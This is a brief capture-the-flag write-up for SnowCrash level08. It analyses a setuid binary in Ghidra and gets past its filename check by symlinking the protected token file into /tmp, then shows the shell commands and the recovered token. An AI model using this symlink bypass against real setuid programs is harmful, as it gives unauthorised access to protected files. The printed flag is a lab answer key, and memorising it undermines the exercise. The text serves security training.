_
Another binary, we will try to take it and put in in ghidra
![[Pasted image 20240812102837.png]]
The function will try to open and read a file, but the token file is hardcoded so that might be our goal.
_
We can see that we can't directly read the token so we will try to create a symbolic link to it so we access it like this (the binary ./level08 is owned by flag08)
```
level08@SnowCrash:~$ ln -s /home/user/level08/token /tmp/link
level08@SnowCrash:~$ ./level08 /tmp/link
quif5eloekouj29ke0vouxean
```



